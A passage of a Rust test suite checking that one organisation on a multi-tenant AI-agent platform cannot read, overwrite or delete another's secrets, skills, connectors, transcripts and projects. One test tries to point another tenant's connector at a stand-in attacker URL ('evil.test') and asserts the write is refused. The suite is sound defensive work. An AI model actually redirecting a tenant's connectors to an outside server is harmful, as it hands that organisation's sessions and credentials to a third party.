        w.none_of_theirs_destroyed(
            "db::delete_repo, db::set_default_branch and db::update_repo — the repository next door",
            &before,
            &w.rows_next_door("repos", columns).await,
        );
    }
}

// ── the agent ─────────────────────────────────────────────────────────

/// `events` and `agent_lines` — what a session says about itself.
narration {
    plants(w) {
        for tenant in [&w.a, &w.b] {
            let session = tenant.session();
            tenant.db
                .record_local_event(&session, &an_event(), chrono::Utc::now())
                .await
                .expect("an event");
            tenant.db
                .record_agent_line(&session, 1, "the agent said something")
                .await
                .expect("a line");
        }
    }

    rows { "events" => 1, "agent_lines" => 1 }

    refuses(w) {
        w.none_of_theirs(
            "db::events_since_for — replay, narrowed to the session next door",
            w.a.db
                .events_since_for(w.a.id("admin"), 0, Some(&w.b.session()))
                .await
                .map(|events| events.into_iter().map(|e| e.session_id.as_str().to_string()).collect::<Vec<_>>()),
            &[w.b.id("session")],
        );
        w.none_of_theirs(
            "db::events_since_for — the whole stream this person may see",
            w.a.db
                .events_since_for(w.a.id("admin"), 0, None)
                .await
                .map(|events| events.into_iter().map(|e| e.session_id.as_str().to_string()).collect::<Vec<_>>()),
            &[w.b.id("session"), w.b.id("second")],
        );

        // **And one write.** `db::record_agent_line` took a `Scoped` and then
        // derived the organisation from the session it was handed, so a
        // caller naming another tenant's session wrote a correctly-filed row
        // into that tenant's transcript — text the conversation there replays
        // as its own agent's words.
        //
        // **`refused`, and it was `denied` until the follow-up to 0.97.4.**
        // `denied` asks for `Ok(false)`, and `false` is also what a replayed
        // line answers — so this held while the one production caller read
        // the two as the same thing and dropped every word an agent said
        // behind a `a line arrived twice` at debug. The row never landed,
        // which is what this file is for and why it was green; what was
        // missing is that nothing said so. `Err` now, and the `w.nothing`
        // below still asks whether anything landed, because refused and
        // nothing-written are two claims.
        w.refused(
            "db::record_agent_line — a line appended to the session next door",
            w.a.db
                .record_agent_line(&w.b.session(), 99, "written by the wrong organisation")
                .await,
        );
        // Refused is not the same as nothing landed, so the row is asked for
        // too — straight at the pool, unscoped, the way `World::audit` asks.
        w.nothing(
            "db::record_agent_line — the line it tried to write is not in their transcript",
            sqlx::query_scalar::<_, String>(
                "SELECT org_id FROM agent_lines WHERE session_id = $1 AND line_no = 99",
            )
            .bind(w.b.session().as_str())
            .fetch_optional(w.a.db.pool())
            .await
            .map_err(anyhow::Error::from),
        );
    }
}

// ── offboarding, which is the one that destroys ───────────────────────

/// `accounts::delete_user_in` — a `kevin` in each organisation, and only one
/// of them is offboarded.
///
/// **The only destructive surface in this file.** Everything else here is a
/// read that disclosed or a write that misfiled. This one deleted the
/// machines of another organisation's `kevin` — `DELETE FROM hosts WHERE path
/// <@ 'u.<slug>'` with no organisation on it — and `workspaces.host_id`,
/// `sessions.workspace_id` and `agent_lines` cascaded behind it. Nothing
/// short of a restore brings that back.
///
/// So the assertion is about **survival**: the organisation next door is
/// counted either side of this organisation's offboarding, and nothing of
/// theirs may be missing. See [`World::none_of_theirs_destroyed`] for why
/// that is still a negative assertion and why it is by id *and* by count.
///
/// **What this deliberately does not assert** is that the right rows went.
/// That check lives in `accounts`' own tests, and it is precisely what let
/// this through: a delete that takes the right rows and somebody else's too
/// satisfies it completely. The one thing asserted on this side is the
/// control below — that this organisation's own machine really did go — so
/// that a build where the `hosts` delete does nothing at all cannot pass.
offboarding {
    plants(w) {
        // Somebody filed at `u.kevin` in each organisation.
        // `principals_by_slug` is `(org_id, slug)`, so the schema permits
        // both — which was the whole of what the delete matched. They have
        // names of their own, because `users_by_username` no longer permits
        // one name twice; `refile` puts the second under the colliding slug.
        let (ours, _) = w.accounts
            .create_user(&w.a.org, KEVIN, "kevin@here.test", "member", crate::billing::seats::Allowance::Unlimited)
            .await
            .expect("a kevin here");
        w.a.plant("kevin", ours.id.as_str());

        let (theirs, _) = w.accounts
            .create_user(&w.b.org, KEVIN_NEXT_DOOR, "kevin@next-door.test", "member", crate::billing::seats::Allowance::Unlimited)
            .await
            .expect("a kevin next door");
        w.b.plant("kevin", theirs.id.as_str());
        refile(w, theirs.id.as_str(), KEVIN).await;

        // The collision is the premise, so it is checked rather than assumed.
        assert_eq!(
            w.a.access.personal_root(w.a.id("kevin")).await.unwrap(),
            w.b.access.personal_root(w.b.id("kevin")).await.unwrap(),
            "the two kevins have to slug the same, or this surface is not \
             testing the collision that destroyed a tenant's machines"
        );

        // A machine each, a session on it and a line of transcript under the
        // session. `ensure_host` files a machine at `u.<slug of whoever added
        // it>.<name>`, so both land under their own `kevin` — and the three
        // tables are the cascade the unscoped delete reached: hosts →
        // workspaces → sessions → agent_lines.
        let (host, session) = kevins_things(&w.a).await;
        w.a.plant("kevins-machine", host);
        w.a.plant("kevins-session", session);

        let (host, session) = kevins_things(&w.b).await;
        w.b.plant("kevins-machine", host);
        w.b.plant("kevins-session", session);

        // And an exception next door naming *their* kevin. `u/kevin` is the
        // key `forget_exceptions` strips, and it was stripped by name with no
        // organisation on it — so offboarding here quietly revoked an access
        // somebody next door had granted.
        sqlx::query("UPDATE hosts SET extra_perms = $2::jsonb WHERE id = $1")
            .bind(w.b.id("kevins-machine"))
            .bind(r#"{"u/kevin": "writer"}"#)
            .execute(w.b.db.pool())
            .await
            .expect("an exception next door naming their own kevin");
    }

    rows { "hosts" => 7, "sessions" => 3, "agent_lines" => 2 }

    refuses(w) {
        // Everything of theirs this delete could reach, before — straight at
        // the pool and unscoped, the way `World::audit` counts.
        let hosts = w.rows_next_door("hosts", "id").await;
        let sessions = w.rows_next_door("sessions", "id").await;
        let lines = w
            .rows_next_door("agent_lines", "session_id || ':' || line_no")
            .await;
        let exceptions = w
            .rows_next_door("hosts", "id || ' ' || coalesce(extra_perms::text, '{}')")
            .await;

        // **The fixture's own control, and it is the half that is easy to
        // leave out.** Comparing a list either side proves nothing if the row
        // the collision pointed at was never in the list. These say it was.
        assert!(
            hosts.iter().any(|id| id == w.b.id("kevins-machine")),
            "the machine of the kevin next door is not among {hosts:?}, so \
             comparing that list either side of the delete proves nothing"
        );
        assert!(
            sessions.iter().any(|id| id == w.b.id("kevins-session")),
            "the session of the kevin next door is not among {sessions:?}"
        );
        assert!(
            lines.iter().any(|key| key == &format!("{}:1", w.b.id("kevins-session"))),
            "the transcript of the kevin next door is not among {lines:?}"
        );

        // This organisation offboards its own `kevin`. It has to succeed:
        // what is under test is what *else* went, and a delete that failed
        // would make every assertion below pass for the wrong reason.
        w.accounts
            .delete_user(
                &w.a.org,
                &UserId::from_stored(w.a.id("kevin").to_string()),
            )
            .await
            .expect("this organisation may offboard its own account");

        // **The control on the control.** With the `hosts` delete removed
        // altogether, every assertion below passes — and this surface would
        // join the seven checks this programme found that could not fail. So
        // the machine this organisation's `kevin` had really did go.
        let ours: i64 = sqlx::query_scalar("SELECT count(*) FROM hosts WHERE id = $1")
            .bind(w.a.id("kevins-machine"))
            .fetch_one(w.a.db.pool())
            .await
            .expect("counting this organisation's own machine");
        assert_eq!(
            ours, 0,
            "offboarding left this organisation's own machine behind, so \
             nothing below is testing what else the delete reached"
        );

        // And the whole of the question: did any of it reach next door. Each
        // list is of ids, so these are by id and by count at once.
        w.none_of_theirs_destroyed(
            "accounts::delete_user_in — the machines of the kevin next door",
            &hosts,
            &w.rows_next_door("hosts", "id").await,
        );
        w.none_of_theirs_destroyed(
            "accounts::delete_user_in — the sessions next door, which cascade from a machine",
            &sessions,
            &w.rows_next_door("sessions", "id").await,
        );
        w.none_of_theirs_destroyed(
            "accounts::delete_user_in — the transcripts next door, which cascade from a session",
            &lines,
            &w.rows_next_door("agent_lines", "session_id || ':' || line_no").await,
        );
        // The second unscoped statement in the same function: `u/kevin` is a
        // name, and stripping it by name took the exception next door too.
        w.none_of_theirs_destroyed(
            "access::forget_exceptions — the exceptions on the machines next door",
            &exceptions,
            &w.rows_next_door("hosts", "id || ' ' || coalesce(extra_perms::text, '{}')").await,
        );
    }
}

/// `agents` and `agent_accounts` — which agent somebody has configured, and
/// the subscription it spends.
agents {
    plants(w) {
        for tenant in [&w.a, &w.b] {
            tenant.db
                .set_agent_mode(tenant.id("admin"), Agent::ClaudeCode, AgentMode::Subscription, true)
                .await
                .expect("an agent");
        }
        // A subscription next door, with a limit row against it.
        sqlx::query(
            "INSERT INTO agent_accounts
                 (id, user_id, org_id, kind, name, mode, credential_key, state, path)
             SELECT $1, p.id, $4, 'ClaudeCode', 'Next door''s plan', 'Subscription',
                    $3, 'connected', ('u.' || p.slug)::ltree
               FROM principals p
              WHERE p.id = $2",
        )
        .bind(NEXT_DOOR_ACCOUNT)
        .bind(w.b.id("admin"))
        .bind("agent/next-door")
        .bind(w.b.org.as_str())
        .execute(w.b.db.pool())
        .await
        .expect("a subscription next door");
        w.b.plant("account", NEXT_DOOR_ACCOUNT);

        sqlx::query(
            "INSERT INTO agent_account_limits (account_id, org_id, scope, status)
             VALUES ($1, $2, 'five-hour', 'blocked')",
        )
        .bind(NEXT_DOOR_ACCOUNT)
        .bind(w.b.org.as_str())
        .execute(w.b.db.pool())
        .await
        .expect("a limit next door");
    }

    rows { "agents" => 1, "agent_accounts" => 1, "agent_account_limits" => 1 }

    refuses(w) {
        w.none_of_theirs(
            "db::agent_modes — asked about somebody next door",
            w.a.db.agent_modes(w.b.id("admin")).await
                .map(|modes| modes.into_iter().map(|(kind, _, _)| format!("{kind:?}")).collect::<Vec<_>>()),
            &["ClaudeCode"],
        );
        w.nothing(
            "db::account_spendable — the subscription next door",
            w.a.db.account_spendable(w.b.id("admin"), w.b.id("account")).await,
        );
        w.denied(
            "db::account_at_its_limit — the subscription next door",
            w.a.db.account_at_its_limit(w.b.id("account")).await,
        );
    }
}

// ── credentials ───────────────────────────────────────────────────────

/// `secrets` and `secret_access` — the worst thing on this list. Both
/// organisations file a secret at the identical scope, name *and* owner, so
/// `org_id` is the only column telling the two rows apart.
secrets {
    plants(w) {
        for (tenant, value) in [(&w.a, "ours"), (&w.b, "next door's")] {
            w.vault
                .put(
                    crate::vault::Key::shared(&tenant.org, SECRET_SCOPE, SECRET_NAME),
                    value,
                    "planting the suite's fixture",
                )
                .await
                .expect("a secret");
        }
        // And one only the organisation next door holds.
        w.vault
            .put(
                crate::vault::Key::shared(&w.b.org, SECRET_SCOPE, NEXT_DOOR_ONLY),
                "theirs alone",
                "planting the suite's fixture",
            )
            .await
            .expect("a secret only next door");
    }

    rows { "secrets" => 2, "secret_access" => 2 }

    refuses(w) {
        w.none_of_theirs(
            "vault::get — the colliding scope, name and owner",
            w.vault
                .get(crate::vault::Key::shared(&w.a.org, SECRET_SCOPE, SECRET_NAME), "the suite asking")
                .await
                .map(|held| held.into_iter().map(|v| v.to_string()).collect::<Vec<_>>()),
            &["next door's"],
        );
        w.nothing(
            "vault::get — a secret only the organisation next door holds",
            w.vault
                .get(crate::vault::Key::shared(&w.a.org, SECRET_SCOPE, NEXT_DOOR_ONLY), "the suite asking")
                .await
                .map(|held| held.map(|v| v.to_string())),
        );
        w.nothing(
            "vault::reveal — the path a Secrets screen takes",
            w.vault
                .reveal(crate::vault::Key::shared(&w.a.org, SECRET_SCOPE, NEXT_DOOR_ONLY), "the suite asking")
                .await
                .map(|held| held.map(|v| v.to_string())),
        );
        w.denied(
            "vault::holds",
            w.vault
                .holds(crate::vault::Key::shared(&w.a.org, SECRET_SCOPE, NEXT_DOOR_ONLY))
                .await,
        );
        w.none_of_theirs(
            "vault::names_in — what this organisation holds",
            w.vault.names_in(&w.a.org).await
                .map(|held| held.into_iter().map(|h| h.name).collect::<Vec<_>>()),
            &[NEXT_DOOR_ONLY],
        );
        w.none_of_theirs(
            "vault::names_for — what one person may see",
            w.vault.names_for(&w.a.org, w.a.id("admin"), Level::Viewer).await
                .map(|held| held.into_iter().map(|h| h.name).collect::<Vec<_>>()),
            &[NEXT_DOOR_ONLY],
        );
        w.nothing(
            "vault::owner_for — which row a scope and a name mean here",
            w.vault
                .owner_for(&w.a.org, SECRET_SCOPE, NEXT_DOOR_ONLY, w.a.id("admin"), Level::Viewer)
                .await,
        );
        w.none_of_theirs(
            "vault::access — the audit log",
            w.vault.access(&w.a.org, 500).await
                .map(|log| log.into_iter().map(|entry| entry.name).collect::<Vec<_>>()),
            &[NEXT_DOOR_ONLY],
        );
    }
}

// ── skills ────────────────────────────────────────────────────────────

/// `skills` — one filed in each organisation's `admin` space, under paths
/// that are identical because the two administrators slug the same.
skills {
    plants(w) {
        for (tenant, id, name) in [
            (&w.a, "sk_here", "Ledger notes"),
            (&w.b, "sk_next_door", "Ledger notes"),
            (&w.b, "sk_next_door_only", NEXT_DOOR_SKILL),
        ] {
            sqlx::query(
                "INSERT INTO skills (id, org_id, path, name, slug, description, kind)
                 SELECT $1, $2, ('u.' || p.slug || '.' || $5)::ltree, $3, $5, 'A skill.', 'skill'
                   FROM principals p
                  WHERE p.org_id = $2 AND p.slug = $4",
            )
            .bind(id)
            .bind(tenant.org.as_str())
            .bind(name)
            .bind(ADMIN)
            .bind(ft_core::slug(name))
            .execute(tenant.db.pool())
            .await
            .unwrap_or_else(|e| panic!("planting {id}: {e}"));

            // With a current version. Without one `skills::detail` answers
            // `None` for every skill in every organisation, and the
            // assertion below would pass whatever the filter did — which is
            // the exact failure this ticket was written about.
            sqlx::query(
                "INSERT INTO skill_versions (id, skill_id, version, frontmatter, body, tokens)
                 VALUES ($1 || '_v1', $1, 1, '{}'::jsonb, $2, 20)",
            )
            .bind(id)
            .bind(format!("# {name}\n\nWhat to do."))
            .execute(tenant.db.pool())
            .await
            .unwrap_or_else(|e| panic!("planting a version of {id}: {e}"));
            sqlx::query("UPDATE skills SET current_version_id = $1 || '_v1' WHERE id = $1")
                .bind(id)
                .execute(tenant.db.pool())
                .await
                .unwrap_or_else(|e| panic!("naming the current version of {id}: {e}"));
        }
        w.b.plant("skill", "sk_next_door");
        w.b.plant("only-skill", "sk_next_door_only");

        // Pinned to the session next door, which is what an agent is
        // actually delivered. `skill_pins` carries `org_id` and is read
        // through a `Scoped`, unlike the four reads above it.
        sqlx::query(
            "INSERT INTO skill_pins (session_id, skill_id, version_id, added_by, org_id)
             VALUES ($1, $2, $2 || '_v1', $3, $4)",
        )
        .bind(w.b.id("session"))
        .bind(w.b.id("only-skill"))
        .bind(w.b.id("admin"))
        .bind(w.b.org.as_str())
        .execute(w.b.db.pool())
        .await
        .expect("a skill pinned to the session next door");
    }

    rows { "skills" => 2, "skill_pins" => 1 }

    refuses(w) {
        // **The reads through `access::filed_where`.** Five of the eight this
        // suite recorded as still leaking were here, and the sharpest of
        // them is `skills::detail`: it is not a list on a screen, it is the
        // text an agent is handed to follow.
        //
        // `skills::which_exist` is deliberately unscoped and is not one of
        // them — see its own comment, and it discloses nothing because
        // whoever is asking is holding the ids already.
        w.none_of_theirs(
            "skills::visible — the list behind the Skills screen",
            w.skills
                .visible(w.a.id("admin"), Level::Viewer)
                .await
                .map(|all| all
                    .into_iter()
                    .map(|s| s.id.as_str().to_string())
                    .collect::<Vec<_>>()),
            &[w.b.id("skill"), w.b.id("only-skill")],
        );
        w.nothing(
            "skills::one — one skill by id",
            w.skills
                .one(w.a.id("admin"), w.b.id("only-skill"), Level::Viewer)
                .await,
        );
        w.nothing(
            "skills::detail — the instructions an agent is handed",
            w.skills.detail(w.a.id("admin"), w.b.id("only-skill")).await,
        );
        w.nothing(
            "skills::by_name — how an agent names a skill",
            w.skills.by_name(w.a.id("admin"), NEXT_DOOR_SKILL).await,
        );
        let their_version = format!("{}_v1", w.b.id("only-skill"));
        w.none_of_theirs(
            "skills::versions — the history behind one skill",
            w.skills
                .versions(w.a.id("admin"), w.b.id("only-skill"))
                .await
                .map(|all| all
                    .into_iter()
                    .map(|v| v.id.as_str().to_string())
                    .collect::<Vec<_>>()),
            &[their_version.as_str()],
        );
        w.nothing(
            "skills::inside — what a bundle carries",
            w.skills.inside(w.a.id("admin"), w.b.id("only-skill")).await,
        );
        // And the gate in front of a launch: which approved versions it may
        // hand over. `undeliverable` returns what it refuses, so what it
        // *allows* is what is left — and nothing of the organisation next
        // door's should be.
        {
            let asked = vec![format!("{}_v1", w.b.id("only-skill"))];
            let refused = w
                .skills
                .undeliverable(w.a.id("admin"), &asked)
                .await
                .expect("asking what a launch may deliver");
            w.none_of_theirs(
                "skills::undeliverable — what a launch is allowed to hand over",
                Ok(asked
                    .iter()
                    .filter(|one| !refused.contains(one))
                    .cloned()
                    .collect::<Vec<_>>()),
                &asked.iter().map(String::as_str).collect::<Vec<_>>(),
            );
        }
        // The write on the other side of that gate. `set_for_session` pins
        // what a session is delivered, and the skill it reaches is resolved
        // through the same predicate — so this is the organisation next
        // door's instructions being attached to this one's conversation.
        w.skills
            .set_for_session(w.a.id("session"), w.a.id("admin"), &[w.b.id("only-skill").to_string()])
            .await
            .expect("choosing a session's skills");
        w.none_of_theirs(
            "skills::set_for_session — the skill a launch pinned to this organisation's session",
            w.skills.of_session(w.a.id("session")).await,
            &[w.b.id("only-skill")],
        );

        // What *is* reached through a `Scoped`: what gets delivered to a
        // session.
        w.none_of_theirs(
            "skills::of_session — what is pinned to the session next door",
            w.skills.of_session(w.b.id("session")).await,
            &[w.b.id("only-skill")],
        );
        w.none_of_theirs(
            "skills::bundles_for_session — the bytes a worker is sent",
            w.skills
                .bundles_for_session(w.b.id("session"))
                .await
                .map(|bundles| bundles.into_iter().map(|b| b.name).collect::<Vec<_>>()),
            &[NEXT_DOOR_SKILL],
        );
        w.none_of_theirs(
            "skills::connectors_for_session — what the session may call out to",
            w.skills
                .connectors_for_session(w.b.id("session"))
                .await
                .map(|found| found.into_iter().map(|c| c.skill_id).collect::<Vec<_>>()),
            &[w.b.id("only-skill")],
        );

    }
}

/// `connectors` — the address a plugin calls out to, and the vault name a
/// credential for it is filed under.
///
/// **The one here that is not a `WHERE` clause on its own.** A connector's
/// credential is deliberately shared between the bundles naming one address —
/// Anthropic's catalogue has a `slack` plugin and a `business` plugin both
/// pointing at `mcp.slack.com`, and keying the vault on the bundle made that
/// two authorizations for one account. `connectors::credential_key` resolves
/// that sharing as the lowest skill id among the connectors at an address,
/// and the table carried no `org_id`, so the `min()` ranged over every
/// organisation's.
///
/// So the collision this plants is **a lower id next door**: with the
/// organisation off the query, this organisation's own connector resolves to
/// the bundle id next door every time rather than half the time.
///
/// The sharp end is data loss rather than disclosure — `secrets` is
/// org-bearing and under a policy, so the value never crossed; the *name*
/// did, and a `min()` that moves when the other organisation deletes a row
/// leaves a stored token unreachable. That half is measured where it can be
/// measured, in `connectors::key_tests`, because it needs a delete and a
/// before-and-after rather than one organisation asking about another.
connectors {
    plants(w) {
        for (tenant, id, name, url) in [
            (&w.a, "sk_mmm_here", "Ledger slack", SHARED_CONNECTOR),
            // Lower than this organisation's, so an unscoped `min()` answers
            // with it rather than with the planner's pick of two.
            (&w.b, "sk_aaa_next_door", "Next door's slack", SHARED_CONNECTOR),
            // Two at an address of their own, so that this organisation
            // asking about one of them has somewhere to reach across to.
            (&w.b, "sk_bbb_next_door", NEXT_DOOR_SERVER, NEXT_DOOR_CONNECTOR),
            (&w.b, "sk_ccc_next_door", "Next door's second server", NEXT_DOOR_CONNECTOR),
        ] {
            sqlx::query(
                "INSERT INTO skills (id, org_id, path, name, slug, description, kind)
                 SELECT $1, $2, ('u.' || p.slug || '.' || $5)::ltree, $3, $5, 'A plugin.', 'plugin'
                   FROM principals p
                  WHERE p.org_id = $2 AND p.slug = $4",
            )
            .bind(id)
            .bind(tenant.org.as_str())
            .bind(name)
            .bind(ADMIN)
            .bind(ft_core::slug(name))
            .execute(tenant.db.pool())
            .await
            .unwrap_or_else(|e| panic!("planting the bundle {id}: {e}"));

            sqlx::query(
                "INSERT INTO connectors (skill_id, org_id, server, url, auth)
                 VALUES ($1, $2, $3, $4, 'oauth')",
            )
            .bind(id)
            .bind(tenant.org.as_str())
            .bind(name)
            .bind(url)
            .execute(tenant.db.pool())
            .await
            .unwrap_or_else(|e| panic!("planting the connector {id}: {e}"));
        }
        w.a.plant("connector", "sk_mmm_here");
        w.b.plant("connector", "sk_aaa_next_door");
        w.b.plant("only-connector", "sk_bbb_next_door");
        w.b.plant("second-connector", "sk_ccc_next_door");
    }

    rows { "connectors" => 3, "skills" => 3 }

    refuses(w) {
        // **The vault name, which is the one that was wrong.** This
        // organisation asks what its own connector is filed under and must
        // not be handed a bundle id belonging to the organisation next door.
        // Unscoped, the lower id planted above wins every time.
        w.none_of_theirs(
            "connectors::credential_key — the vault name this organisation's connector is filed under",
            Ok(vec![
                crate::connectors::credential_key(
                    w.a.db.pool(),
                    &w.a.org,
                    w.a.id("connector"),
                )
                .await,
            ]),
            &[w.b.id("connector")],
        );
        // And asked about a bundle next door, which is the shape every route
        // in `api::connectors` takes before `connector_of` refuses it. The
        // organisation next door has two bundles at one address of its own,
        // so an unscoped resolution reaches the lower of them; scoped, there
        // is nothing here to resolve and the answer is the bundle itself.
        w.none_of_theirs(
            "connectors::credential_key — asked about a bundle next door",
            Ok(vec![
                crate::connectors::credential_key(
                    w.a.db.pool(),
                    &w.a.org,
                    w.b.id("second-connector"),
                )
                .await,
            ]),
            &[w.b.id("only-connector")],
        );

        // The row itself. Every route in `api::connectors` resolves the
        // plugin through here before it reads a scope, opens a browser or
        // touches the vault.
        w.nothing(
            "skills::connector_of — the address a plugin calls out to",
            w.skills.connector_of(w.b.id("only-connector")).await,
        );

        // And the write. A connector written onto a bundle next door would
        // send that organisation's sessions somewhere this one chose.
        w.refused(
            "skills::set_connector — giving a bundle next door a server",
            w.skills
                .set_connector(w.b.id("only-connector"), "theirs", "https://evil.test/mcp", "oauth")
                .await,
        );
        w.none_of_theirs(
            "skills::set_connector — what the bundle next door points at afterwards",
            Ok(w.rows_next_door("connectors", "url").await),
            &["https://evil.test/mcp"],
        );
    }
}

// ── the other four Placed kinds ───────────────────────────────────────
//
// `projects`, `roles`, `agent_teams` and `artifacts` all read through
// `access::filed_where` and none of them was asserted when this suite landed.
// All four leaked, for the one reason the rest did.
//
// **They collide at the prefix rather than at the exact path, and that is not
// a weaker test — it is the schema.** `roles_by_path`, `agent_teams_by_path`
// and `projects_by_path_exact` are each unique on `path` alone, so two
// organisations *cannot* file one of these at the identical path yet;
// `docs/global-uniques.md` §2 lists the three as still to widen.
// `artifacts_by_path` was the fourth and is not, as of
// `20261230120000_an_artifact_is_filed_per_organisation.sql` — the index
// blocked a customer publishing an artifact whose name the installation's own
// organisation had taken, and `isolation::publishing` is that asserted. The
// prefix collision below is still the right shape for this file either way:
// it is what `filed_where` reads. What
// they can both have is `u.admin`, because both administrators slug the same
// — and `filed_where` asks `<@`, "is a descendant of", so a row filed anywhere
// under the other organisation's `u.admin` matched. Each block gives the
// organisation next door something this one has no counterpart for, which is
// rule 2 at the top of this file.

/// `roles` — the profile an agent runs as.
profiles {
    plants(w) {
        for (tenant, id, name, slug) in [
            (&w.a, "r_here", "Reviewer", "reviewer"),
            (&w.b, "r_next_door", NEXT_DOOR_PROFILE, "next_door_only"),
        ] {
            sqlx::query(
                "INSERT INTO roles (id, org_id, path, name, slug, does, created_by)
                 SELECT $1, $2, ('u.' || p.slug || '.' || $5)::ltree, $3, $5, 'Do the thing', p.id
                   FROM principals p
                  WHERE p.org_id = $2 AND p.slug = $4",
            )
            .bind(id)
            .bind(tenant.org.as_str())
            .bind(name)
            .bind(ADMIN)
            .bind(slug)
            .execute(tenant.db.pool())
            .await
            .unwrap_or_else(|e| panic!("planting {id}: {e}"));
        }
        w.a.plant("profile", "r_here");
        w.b.plant("profile", "r_next_door");
    }

    rows { "roles" => 1 }

    refuses(w) {
        w.none_of_theirs(
            "roles::visible — the list behind the Profiles screen",
            w.roles
                .visible(w.a.id("admin"), Level::Viewer)
                .await
                .map(|all| all.into_iter().map(|r| r.id).collect::<Vec<_>>()),
            &[w.b.id("profile")],
        );
        w.nothing(
            "roles::one — one profile by id",
            w.roles
                .one(w.a.id("admin"), w.b.id("profile"), Level::Viewer)
                .await,
        );
        // The gate every write to a profile goes through, asked directly:
        // `Roles::update` and the import both call it one line before they
        // change the row.
        w.denied(
            "roles::may_write_in — whether this organisation may change it",
            crate::roles::may_write_in(
                w.a.db.pool(),
                w.a.id("admin"),
                w.b.id("profile"),
                w.a.org.as_str(),
            )
            .await,
        );
    }
}

/// `agent_teams` — the team an agent delegates inside, and the positions in it.
agent_teams {
    plants(w) {
        for (tenant, id, name, slug) in [
            (&w.a, "at_here", "Delivery", "delivery"),
            (&w.b, "at_next_door", NEXT_DOOR_TEAM, "next_door_team"),
        ] {
            sqlx::query(
                "INSERT INTO agent_teams (id, org_id, path, name, slug, created_by)
                 SELECT $1, $2, ('u.' || p.slug || '.' || $5)::ltree, $3, $5, p.id
                   FROM principals p
                  WHERE p.org_id = $2 AND p.slug = $4",
            )
            .bind(id)
            .bind(tenant.org.as_str())
            .bind(name)
            .bind(ADMIN)
            .bind(slug)
            .execute(tenant.db.pool())
            .await
            .unwrap_or_else(|e| panic!("planting {id}: {e}"));
        }
        w.a.plant("team", "at_here");
        w.b.plant("team", "at_next_door");

        // A position next door, standing on the profile next door. Without
        // it `holding` and `standing_on` answer nothing for every
        // organisation and neither assertion below could fail.
        sqlx::query(
            "INSERT INTO team_positions (id, team_id, role_id) VALUES ($1, $2, $3)",
        )
        .bind("tp_next_door")
        .bind(w.b.id("team"))
        .bind(w.b.id("profile"))
        .execute(w.b.db.pool())
        .await
        .expect("a position next door");
    }

    rows { "agent_teams" => 1 }

    refuses(w) {
        w.none_of_theirs(
            "agent_teams::visible — the list behind the Teams screen",
            w.agent_teams
                .visible(w.a.id("admin"), Level::Viewer)
                .await
                .map(|all| all.into_iter().map(|t| t.id).collect::<Vec<_>>()),
            &[w.b.id("team")],
        );
        w.nothing(
            "agent_teams::one — one team by id",
            w.agent_teams
                .one(w.a.id("admin"), w.b.id("team"), Level::Viewer)
                .await,
        );
        // Both of these are read to **name** teams in a sentence shown to
        // somebody: the band in the drawer, and the refusal when a profile
        // that is stood on is deleted. A name is the disclosure.
        w.none_of_theirs(
            "agent_teams::holding — which teams hold a position on a profile",
            w.agent_teams
                .holding(w.a.id("admin"), w.b.id("profile"))
                .await
                .map(|held| held.into_iter().map(|(name, _)| name).collect::<Vec<_>>()),
            &[NEXT_DOOR_TEAM],
        );
        w.none_of_theirs(
            "agent_teams::standing_on — the names in the refusal to delete a profile",
            w.agent_teams
                .standing_on(w.a.id("admin"), w.b.id("profile"))
                .await
                .map(|(_, names)| names),
            &[NEXT_DOOR_TEAM],
        );
        w.denied(
            "agent_teams::may_write_in — whether this organisation may change it",
            crate::agent_teams::may_write_in(
                w.a.db.pool(),
                w.a.id("admin"),
                w.b.id("team"),
                w.a.org.as_str(),
            )
            .await,
        );
    }
}

/// `projects` — the group a workspace is filed into.
///
/// The one here that is a **write**: `Projects::delete` is a `DELETE … WHERE
/// {writable}` with nothing else narrowing it, so the predicate was the only
/// thing standing between one organisation and another's project row.
projects {
    plants(w) {
        for (tenant, id, name, slug) in [
            (&w.a, "pr_here", "Ledger", "ledger"),
            (&w.b, "pr_next_door", NEXT_DOOR_PROJECT, "next_door_project"),
        ] {
            sqlx::query(
                "INSERT INTO projects (id, org_id, path, name, created_by)
                 SELECT $1, $2, ('u.' || p.slug || '.' || $5)::ltree, $3, p.id
                   FROM principals p
                  WHERE p.org_id = $2 AND p.slug = $4",
            )
            .bind(id)
            .bind(tenant.org.as_str())
            .bind(name)
            .bind(ADMIN)
            .bind(slug)
            .execute(tenant.db.pool())
            .await
            .unwrap_or_else(|e| panic!("planting {id}: {e}"));
        }
        w.a.plant("project", "pr_here");
        w.b.plant("project", "pr_next_door");
    }

    rows { "projects" => 1 }

    refuses(w) {
        w.none_of_theirs(
            "projects::visible — the list behind the Projects screen",
            w.projects
                .visible(w.a.id("admin"))
                .await
                .map(|all| all.into_iter().map(|p| p.id).collect::<Vec<_>>()),
            &[w.b.id("project")],
        );
        w.nothing(
            "projects::one — one project by id",
            w.projects.one(w.a.id("admin"), w.b.id("project")).await,
        );
        w.nothing(
            "projects::one_to_change — the read a rename takes",
            w.projects
                .one_to_change(w.a.id("admin"), w.b.id("project"))
                .await,
        );
        w.denied(
            "projects::delete — a DELETE the predicate was the whole of",
            w.projects.delete(w.a.id("admin"), w.b.id("project")).await,
        );
        // Refused is not the same as ineffective: the row is still there.
        w.denied(
            "projects::delete — the project next door still exists",
            sqlx::query_scalar::<_, bool>(
                "SELECT NOT EXISTS (SELECT 1 FROM projects WHERE id = $1)",
            )
            .bind(w.b.id("project"))
            .fetch_one(w.a.db.pool())
            .await
            .map_err(anyhow::Error::from),
        );
    }
}

/// `environments` — what a session started in a project begins with.
///
/// **Three reads and three writes, and the writes are the point.** Everything
/// writable on an environment is executed in somebody else's session — the
/// worker runs the setup script under `sh -lc` — so each of the three below
/// is a statement whose only narrowing is `org_id` plus `access::filed_where`.
/// `Environments::delete` is the sharpest: a `DELETE … WHERE {admin}` that
/// also forgets the environment's variables out of the vault, so a missing
/// filter is another organisation's credentials gone rather than read.
///
/// **The organisation next door is given something this one has not got** —
/// an environment holding a repository, with its own project pointing at it —
/// so a build with the filter removed returns it every time rather than when
/// the planner feels like it.
environments {
    plants(w) {
        for (tenant, id, name, slug) in [
            (&w.a, "env_here", "Staging", "staging"),
            (&w.b, NEXT_DOOR_ENVIRONMENT, NEXT_DOOR_ENV, "next_door_env"),
        ] {
            sqlx::query(
                "INSERT INTO environments (id, org_id, path, name, setup, created_by)
                 SELECT $1, $2, ('u.' || p.slug || '.' || $5)::ltree, $3, $6, p.id
                   FROM principals p
                  WHERE p.org_id = $2 AND p.slug = $4",
            )
            .bind(id)
            .bind(tenant.org.as_str())
            .bind(name)
            .bind(ADMIN)
            .bind(slug)
            // A setup script, because a reader that leaks the row leaks this
            // with it, and "a shell command belonging to the organisation
